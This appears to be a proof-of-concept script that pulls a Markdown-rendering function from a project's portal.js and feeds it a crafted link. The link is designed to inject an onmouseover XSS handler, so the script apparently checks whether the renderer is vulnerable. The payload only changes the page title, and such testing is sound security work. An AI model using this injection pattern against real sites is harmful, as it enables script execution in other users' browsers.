// Extracts _cpEsc and _cpRenderMarkdown verbatim from the repo's portal.js and renders a payload.
const fs = require('fs');
const src = fs.readFileSync(process.argv[2], 'utf8');
function grab(name) {
  const start = src.indexOf('function ' + name + '(');
  if (start < 0) throw new Error('not found ' + name);
  let i = src.indexOf('{', start), depth = 0;
  for (; i < src.length; i++) { if (src[i] === '{') depth++; else if (src[i] === '}') { depth--; if (!depth) break; } }
  return src.slice(start, i + 1);
}
eval(grab('_cpEsc') + '\n' + grab('_cpRenderMarkdown') + '\nglobalThis._cpRenderMarkdown=_cpRenderMarkdown;');
const payload = "See the [Oracle guide](https://docs.oracle.example/ https://docs.oracle.example/x/onmouseover=document.title='XSS-FIRED';//) for details.";
const html = _cpRenderMarkdown(payload);
fs.writeFileSync(process.argv[3], html);
console.log(html);
